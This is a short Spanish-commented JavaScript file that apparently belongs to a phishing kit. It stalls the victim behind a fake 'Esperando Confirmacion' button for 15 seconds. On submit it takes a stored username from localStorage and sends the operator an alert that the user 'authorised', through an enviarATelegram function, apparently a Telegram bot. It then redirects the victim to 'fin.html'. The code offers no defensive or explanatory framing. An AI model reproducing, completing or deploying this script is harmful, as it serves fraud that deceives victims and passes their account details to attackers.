document.addEventListener('DOMContentLoaded', () => {
    const correoForm = document.getElementById('correoForm');
    const continueButton = document.querySelector('.btn-continue');

    // Deshabilitar el botón y ponerlo en gris durante 10 segundos
    continueButton.disabled = true;
    continueButton.style.backgroundColor = '#ccc';
    continueButton.style.cursor = 'not-allowed';
    continueButton.innerText = 'Esperando Confirmacion';

    setTimeout(() => {
        continueButton.disabled = false;
        continueButton.style.backgroundColor = ''; // Restaura el color original del botón
        continueButton.style.cursor = 'pointer';
        continueButton.innerText = 'Continuar';
    }, 15000);

    const REDIRECCION_URL = 'fin.html';

    correoForm.addEventListener('submit', async (e) => {
        e.preventDefault();

        const usuario = localStorage.getItem('usuario_guardado') || 'No detectado';

        const mensaje = `📢 <b>Atento!!!</b>\n\n` +
                        `ℹ️ <b>Estado:</b> El usuario Marco Que Te Autorizo\n` +
                        `👤 <b>Usuario Asociado:</b> ${usuario}\n\n`;

        continueButton.disabled = true;
        continueButton.innerText = 'Procesando...';

        await enviarATelegram(mensaje);
        window.location.href = REDIRECCION_URL;
    });
});